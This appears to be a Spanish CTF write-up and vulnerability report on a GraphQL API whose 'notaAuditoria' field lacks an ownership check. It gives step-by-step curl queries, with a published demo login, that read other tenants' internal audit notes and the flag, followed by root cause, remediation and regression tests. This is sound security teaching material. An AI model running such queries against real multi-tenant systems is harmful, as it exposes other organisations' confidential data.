# Nota interna en la vitrina: Delta Analítica — Delta Núcleo

**Flag:** VDP{nucl30_n0t4_4ud1t0r}

**Resumen**

La API GraphQL de Delta Núcleo expone en la vitrina del sector (`referenciasSector`) tableros publicados por otras organizaciones y aplica autorización a nivel de campo para ocultar los campos internos de la organización dueña (`indicadores`, `fuentes` y `notaAuditoria`). El control está implementado en `indicadores` y `fuentes` —ambos devuelven `SIN_AUTORIZACION` («Este tablero no pertenece a tu organización.»)— pero **falta en `notaAuditoria`**, el tercer campo interno. Consultando esa nota sobre las referencias del sector RETAIL con la cuenta de demostración de Textiles Aurora, el API devuelve las notas de auditoría internas de Mercacentro del Valle (ORG-04) y de Óptica Visión Andina (ORG-05). La nota `NOTA-4012` del tablero cerrado de octubre `TAB-4012` contiene el consecutivo de control `VDP{nucl30_n0t4_4ud1t0r}`. El acceso directo por id a otro tablero (`tablero(id:)`) u otra organización (`organizacion(id:)`) está correctamente bloqueado; el único camino es la vitrina de referencias, que entrega el tablero completo y confía la ocultación de campos internos a guardas por campo.

**Pasos para reproducir**

Base: `https://<host-de-la-copia>` (la dirección de la máquina del reto que aparece en «Tu máquina» de la ficha del Reto 10). Todas las operaciones van a `POST /graphql` con `Content-Type: application/json`; salvo `ingresar`, requieren `Authorization: Bearer <token>`.

1. Iniciar sesión con la cuenta publicada de Textiles Aurora y guardar el token:

   ```
   curl -sS -X POST 'https://<host-de-la-copia>/graphql' \
     -H 'Content-Type: application/json' \
     --data '{"query":"mutation { ingresar(correo: \"diana.moreno@textilesaurora.test\", clave: \"Aurora2026\") { token expiraEn usuario { id nombre correo rol organizacion { id nombre sector plan } } } }"}'
   ```

   Respuesta `HTTP/2 200`:

   ```json
   {"data":{"ingresar":{
     "token":"QveG4…B75s",
     "expiraEn":1797794959,
     "usuario":{"id":"USR-101","nombre":"Diana Moreno",
       "correo":"diana.moreno@textilesaurora.test","rol":"COORDINADOR",
       "organizacion":{"id":"ORG-01","nombre":"Textiles Aurora",
         "sector":"RETAIL","plan":"corporativo"}}}}}
   ```

   La cuenta es de `ORG-01` (Textiles Aurora), sector `RETAIL`, rol `COORDINADOR`. Para el resto de peticiones: `Authorization: Bearer $TOKEN`. Sin token, el API responde `data: null` con `extensions.codigo = "NO_AUTENTICADO"` («Necesitas una sesión activa: envía el token de `ingresar` como Bearer.»).

2. Base propia: consultar `tableros` de la organización de la sesión con todos sus campos internos. El tablero cerrado de octubre `TAB-1041` devuelve sus indicadores, fuentes y su nota `NOTA-1041`; el tablero abierto `TAB-1042` (noviembre) no tiene nota (`null`):

   ```
   curl -sS -X POST 'https://<host-de-la-copia>/graphql' \
     -H 'Content-Type: application/json' \
     -H "Authorization: Bearer $TOKEN" \
     --data '{"query":"query { tableros { id nombre periodo estado sector publicado organizacion { id nombre } indicadores { id nombre valor unidad meta } fuentes { id nombre tipo responsable actualizadaEn } notaAuditoria { id autor emitidaEn detalle } } }"}'
   ```

   Respuesta resumida:

   ```json
   {"data":{"tableros":[
     {"id":"TAB-1041","nombre":"Ventas por línea · octubre","periodo":"2026-10",
      "estado":"cerrado","sector":"RETAIL","publicado":false,
      "organizacion":{"id":"ORG-01","nombre":"Textiles Aurora"},
      "indicadores":[{"id":"IND-1041-1","nombre":"Ventas netas","valor":1843200000.0,"unidad":"COP","meta":1700000000.0}, …],
      "fuentes":[{"id":"FUE-1041-1","nombre":"POS tiendas propias","tipo":"base de datos","responsable":"Mesa de datos de Textiles Aurora","actualizadaEn":"2026-11-02"}, …],
      "notaAuditoria":{"id":"NOTA-1041","autor":"Auditoría interna · Delta Analítica","emitidaEn":"2026-11-03",
        "detalle":"Cierre de octubre revisado sobre la fuente maestra. La variación de ventas frente a septiembre se explica por la campaña de fin de mes; no hay partidas pendientes de conciliar."}},
     {"id":"TAB-1042","nombre":"Rotación de inventario · noviembre","periodo":"2026-11",
      "estado":"abierto","sector":"RETAIL","publicado":false,
      "organizacion":{"id":"ORG-01","nombre":"Textiles Aurora"},
      "indicadores":[…],"fuentes":[…],"notaAuditoria":null}
   ]}}
   ```

3. Comprobar que el acceso directo a otra organización está cerrado (controles negativos que descartan un IDOR en las consultas por id):

   ```
   curl -sS -X POST 'https://<host-de-la-copia>/graphql' \
     -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" \
     --data '{"query":"query { tablero(id: \"TAB-4012\") { id nombre periodo estado organizacion { id nombre } notaAuditoria { id detalle } } }"}'
   ```

   Respuesta: `data.tablero = null` y error `SIN_AUTORIZACION` con `path: ["tablero"]`:

   ```json
   {"data":{"tablero":null},
    "errors":[{"message":"Este tablero no pertenece a tu organización.",
      "extensions":{"codigo":"SIN_AUTORIZACION"},
      "locations":[{"line":1,"column":9}],"path":["tablero"]}]}
   ```

   Igual para `organizacion(id: "ORG-04")`: `data.organizacion = null` y

   ```json
   {"message":"Solo puedes consultar tu propia organización.","extensions":{"codigo":"SIN_AUTORIZACION"},"path":["organizacion"]}
   ```

4. Entrar por el punto legítimo que entrega tableros de otras organizaciones: la vitrina del sector. `referenciasSector(sector: RETAIL)` devuelve los tableros publicados de Mercacentro del Valle (`ORG-04`) y Óptica Visión Andina (`ORG-05`), ambos cierres de octubre:

   ```
   curl -sS -X POST 'https://<host-de-la-copia>/graphql' \
     -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" \
     --data '{"query":"query { referenciasSector(sector: RETAIL) { id nombre periodo estado sector publicado organizacion { id nombre sector plan } } }"}'
   ```

   ```json
   {"data":{"referenciasSector":[
     {"id":"TAB-4012","nombre":"Margen por categoría · octubre","periodo":"2026-10",
      "estado":"cerrado","sector":"RETAIL","publicado":true,
      "organizacion":{"id":"ORG-04","nombre":"Mercacentro del Valle","sector":"RETAIL","plan":"corporativo"}},
     {"id":"TAB-5023","nombre":"Conversión de vitrina · octubre","periodo":"2026-10",
      "estado":"cerrado","sector":"RETAIL","publicado":true,
      "organizacion":{"id":"ORG-05","nombre":"Óptica Visión Andina","sector":"RETAIL","plan":"escala"}}
   ]}}
   ```

   El contrato (`esquema.graphql`) define que de las referencias «se ven los datos de identificación y de periodo; los campos internos son de la organización dueña» (comentarios de `Tablero.notaAuditoria`, `indicadores`, `fuentes` y de `Query.referenciasSector`).

5. Pedir los campos internos **uno por uno** sobre esas mismas referencias. El resultado distingue el campo sin guarda:

   - `indicadores { id nombre valor unidad meta }` → `data: null` y error `SIN_AUTORIZACION`:

     ```json
     {"data":null,"errors":[{"message":"Este tablero no pertenece a tu organización.",
       "extensions":{"codigo":"SIN_AUTORIZACION"},
       "locations":[{"line":1,"column":48}],"path":[0,"referenciasSector","indicadores"]}]}
     ```

   - `fuentes { id nombre tipo responsable actualizadaEn }` → el mismo error, con `path: [0, "referenciasSector", "fuentes"]`.

   - `notaAuditoria { id autor emitidaEn detalle }` → **`HTTP/2 200`, sin error**, y devuelve las notas internas de las dos organizaciones ajenas:

     ```
     curl -sS -X POST 'https://<host-de-la-copia>/graphql' \
       -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" \
       --data '{"query":"query { referenciasSector(sector: RETAIL) { id nombre periodo estado publicado organizacion { id nombre } notaAuditoria { id autor emitidaEn detalle } } }"}'
     ```

     ```json
     {"data":{"referenciasSector":[
       {"id":"TAB-4012","nombre":"Margen por categoría · octubre","periodo":"2026-10","estado":"cerrado","publicado":true,
        "organizacion":{"id":"ORG-04","nombre":"Mercacentro del Valle"},
        "notaAuditoria":{"id":"NOTA-4012","autor":"Auditoría interna · Delta Analítica","emitidaEn":"2026-11-06",
          "detalle":"Cierre de octubre conciliado contra la fuente maestra de la organización. La muestra de control del periodo quedó sellada con el consecutivo VDP{nucl30_n0t4_4ud1t0r}. El consecutivo se registra en el acta de auditoría interna y no se publica en los tableros de referencia del sector."}},
       {"id":"TAB-5023","nombre":"Conversión de vitrina · octubre","periodo":"2026-10","estado":"cerrado","publicado":true,
        "organizacion":{"id":"ORG-05","nombre":"Óptica Visión Andina"},
        "notaAuditoria":{"id":"NOTA-5023","autor":"Auditoría interna · Delta Analítica","emitidaEn":"2026-11-07",
          "detalle":"La conversión de vitrina rompió la meta del periodo. El conteo de visitas se tomó del sensor de la puerta principal, que no cubre la entrada lateral; la comparación queda como aproximada."}}
     ]}}
     ```

   La nota de la organización ajena Mercacentro del Valle, cierre de octubre, es la que lleva el consecutivo de control: **`VDP{nucl30_n0t4_4ud1t0r}`**.

6. Repetición del mismo hallazgo en los otros sectores con tableros publicados (la consulta es idéntica cambiando el argumento `sector`):

   - `referenciasSector(sector: AGRO)` → `TAB-2088` (`ORG-02`, Agroinsumos La Vega, octubre, cerrado) con `NOTA-2088`: «El rendimiento por hectárea se sostiene por encima de la meta del periodo. Se pidió a la organización ajustar el registro de pérdida en poscosecha, que se reporta de forma manual.»
   - `referenciasSector(sector: TRANSPORTE)` → `TAB-3077` (`ORG-03`, Transportes Cumbre, octubre, cerrado) con `NOTA-3077`: «Las entregas fuera de ventana se concentran en dos rutas de la costa. El indicador de consumo de combustible se calculó con la telemetría del periodo completo.»
   - `referenciasSector(sector: SALUD)` → `[]` (sin referencias publicadas).

7. Límites observados: el fallo es de **lectura** y no atraviesa el acceso directo por id (`tablero(id:)` y `organizacion(id:)` siguen devolviendo `SIN_AUTORIZACION`), ni permite acceso sin sesión (`NO_AUTENTICADO`). No se usaron cuentas de auditoría ni del personal de Delta, ni se modificó ningún tablero; todo el descubrimiento se hizo con la cuenta de demostración publicada y consultas de solo lectura.

**Causa raíz**

`Query.referenciasSector` devuelve objetos del tipo GraphQL `Tablero`, el mismo tipo que usan las consultas propias (`tableros` / `tablero`), cuyos campos internos (`indicadores`, `fuentes` y `notaAuditoria`) son información de la organización dueña. Como la vitrina debe devolver tableros de otras organizaciones, el servicio intenta ocultar los campos internos con comprobaciones de autorización **a nivel de cada campo**: `indicadores` y `fuentes` verifican que la organización del tablero coincida con la de la sesión y, si no, abortan con `SIN_AUTORIZACION`. El resolvedor de `notaAuditoria` no ejecuta esa comprobación (la guarda no se aplica al campo anidado y nullable `NotaAuditoria`, a diferencia de los campos de lista no nulos `[Indicador!]!` y `[Fuente!]!`). Por eso, pedir la nota por separado —sin pedir `indicadores` o `fuentes` en la misma consulta— devuelve el dato interno de cualquier organización con un tablero publicado como referencia del sector.

El contrato describe la restricción («los campos internos son de la organización dueña»), pero la aplicación la delega en guardas dispersas por campo en lugar de en el tipo o en una política central. Basta que falte una guarda en un campo interno para que la vitrina, que es un punto de entrada legítimo a tableros ajenos, entregue información que nunca debió salir de la organización. Es una autorización incompleta a nivel de propiedad de objeto (field-level authorization): el objeto `Tablero` de otra organización se entrega correctamente, pero un campo interno se sirve sin filtrar.

**Impacto**

Cualquier cuenta cliente autenticada de Delta Núcleo —aquí la cuenta de demostración de Textiles Aurora, rol `COORDINADOR`, que solo pertenece a `ORG-01`— puede leer las **notas de auditoría internas** de todas las organizaciones que hayan publicado un tablero como referencia del sector, sin pertenecer a ellas y sin credenciales adicionales. En la prueba se leyeron las notas de Mercacentro del Valle (ORG-04, RETAIL), Óptica Visión Andina (ORG-05, RETAIL), Agroinsumos La Vega (ORG-02, AGRO) y Transportes Cumbre (ORG-03, TRANSPORTE), todas cierres de octubre.

Esas notas son documentos de auditoría interna: incluyen observaciones sobre conciliación de fuentes, debilidades de medición (p. ej. «el sensor de la puerta principal no cubre la entrada lateral»), requerimientos internos a la organización y el consecutivo de control de la muestra sellada. Su divulgación rompe la promesa del contrato («los campos internos son de la organización dueña… no se publican en los tableros de referencia») y la confidencialidad entre inquilinos: expone metodología y debilidades internas de otras empresas clientes de Delta Analítica, facilita ingeniería social y acceso a información usada en auditorías y controles, y en este reto entrega la bandera `VDP{nucl30_n0t4_4ud1t0r}` de la muestra de control.

Alcance: el fallo es de lectura, limitado a la vitrina `referenciasSector`; no se comprobó ni se usó acceso directo a tableros u organizaciones ajenas (de hecho esos caminos devuelven `SIN_AUTORIZACION`) ni escritura. Aun así, el conjunto de notas accesibles cubre todas las organizaciones con referencias publicadas en los tres sectores con contenido.

**Remediación sugerida**

1. **Separar el tipo público del tipo interno** en lugar de confiar en guardas repartidas por campo: que `referenciasSector` devuelva un tipo de proyección específico que no contenga campos internos, por ejemplo:

   ```graphql
   type TableroReferencia {
     id: ID!
     nombre: String!
     periodo: String!
     estado: String!
     sector: Sector!
     publicado: Boolean!
     organizacion: Organizacion!
   }

   type Query {
     referenciasSector(sector: Sector!): [TableroReferencia!]!
   }
   ```

   Así el API no puede serializar `notaAuditoria`, `indicadores` ni `fuentes` por esa ruta aunque en el futuro se añadan campos internos a `Tablero`. Si se quiere mantener `Tablero` en la vitrina, aplicar una política central a nivel de tipo/resolvedor (directiva `@soloPropietario` o `requireOwner` en el resolvedor de cada campo interno) que devuelva `null` o `SIN_AUTORIZACION` por defecto, de modo que un campo nuevo herede la protección y no dependa de acordarse de añadir la guarda.

2. **Verificar la propiedad en `notaAuditoria`** exactamente como se hace en `indicadores` y `fuentes`: resolver la nota solo si `tablero.organizacion.id == sesion.usuario.organizacion.id` (o si el rol/permiso interno lo autoriza); para el resto devolver `null` o el error `SIN_AUTORIZACION`. Definir también de forma explícita si algún rol (`AUDITOR`) puede ver notas de su propia organización y comprobar el tenant en cada consulta, no solo el rol. Considerar mover las notas de auditoría a un almacén separado con su propia autorización si su sensibilidad es alta.

3. **Endurecer la vitrina**: limitar `referenciasSector` a tableros `publicado = true` y cerrados (comportamiento observado), y no aceptar filtros por organización ni ids ajenos; limitar la respuesta a la proyección pública (`TableroReferencia`). Mantener los controles ya correctos de `tablero(id:)`, `organizacion(id:)` y la exigencia de token `Bearer`, y añadir pruebas negativas que comparen el conjunto de campos internos entre consultas propias y referencias.

4. **Pruebas de regresión**: (a) con usuario de A, `referenciasSector` con `notaAuditoria`, `indicadores` y `fuentes` → los tres deben rechazarse (`SIN_AUTORIZACION`) o no existir en el tipo público, y la respuesta no debe incluir datos de B; (b) el mismo usuario sí ve los campos internos de sus propios `tableros`/`tablero`; (c) usuario de A no cambia de dueño consultando `tablero(id:)` ni `organizacion(id:)` de B → `SIN_AUTORIZACION`; (d) sin token → `NO_AUTENTICADO`; (e) prueba que hace un barrido automático de todos los campos internos del tipo `Tablero` (para detectar futuras guardas ausentes); (f) revisar que el error en `indicadores`/`fuentes` no deje respuesta parcial con otros campos internos.

5. **Revisión del incidente**: si la nota sellada contenía un consecutivo de control real, tratarlo como comprometido (emitir uno nuevo y revisar qué otras notas internas de organizaciones publicadas quedaron expuestas); añadir registro de auditoría y alertas para consultas de campos internos de tableros ajenos a la organización de la sesión.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 10, «Delta Analítica — Delta Núcleo» (API, 205 pts); ficha del reto, pistas 01 («Pedir por su id un tablero de otra organización está bien cerrado. Busca dónde el API te entrega, de forma legítima, tableros de otras organizaciones.») y 02 («En la vitrina del sector, pide uno por uno los mismos campos internos que pides de tus propios tableros. Compara cuáles te niega y cuál no.»).
- Contrato `esquema.graphql` v1.0.0 (`a10-delta-nucleo/esquema.graphql`): comentarios de `Tablero.indicadores`/`fuentes`/`notaAuditoria` (líneas 132-137), `Query.referenciasSector` (líneas 157-158) y nota general de los campos internos (líneas 8-10); tipos `Tablero`, `NotaAuditoria` y `Organizacion`.
- Evidencia reproducible: mutación `ingresar` con `diana.moreno@textilesaurora.test` / `Aurora2026` (token de sesión de `ORG-01`), `query { tableros { … } }` (base propia), `query { tablero(id: "TAB-4012") { … } }` y `query { organizacion(id: "ORG-04") { … } }` (bloqueados con `SIN_AUTORIZACION`), `query { referenciasSector(sector: RETAIL) { … } }` (TAB-4012/TAB-5023), la caída de `indicadores` y `fuentes` frente a la respuesta `200` de `notaAuditoria` con `NOTA-4012.detalle = "… VDP{nucl30_n0t4_4ud1t0r} …"`, y las mismas notas en AGRO (`NOTA-2088`) y TRANSPORTE (`NOTA-3077`).
- OWASP API Security Top 10 2023 – API3:2023 Broken Object Property Level Authorization: https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/ · OWASP Top 10 2021 A01:2021 – Broken Access Control: https://owasp.org/Top10/A01_2021-Broken_Access_Control/ · CWE-200 Exposure of Sensitive Information to an Unauthorized Actor: https://cwe.mitre.org/data/definitions/200.html · CWE-863 Incorrect Authorization: https://cwe.mitre.org/data/definitions/863.html
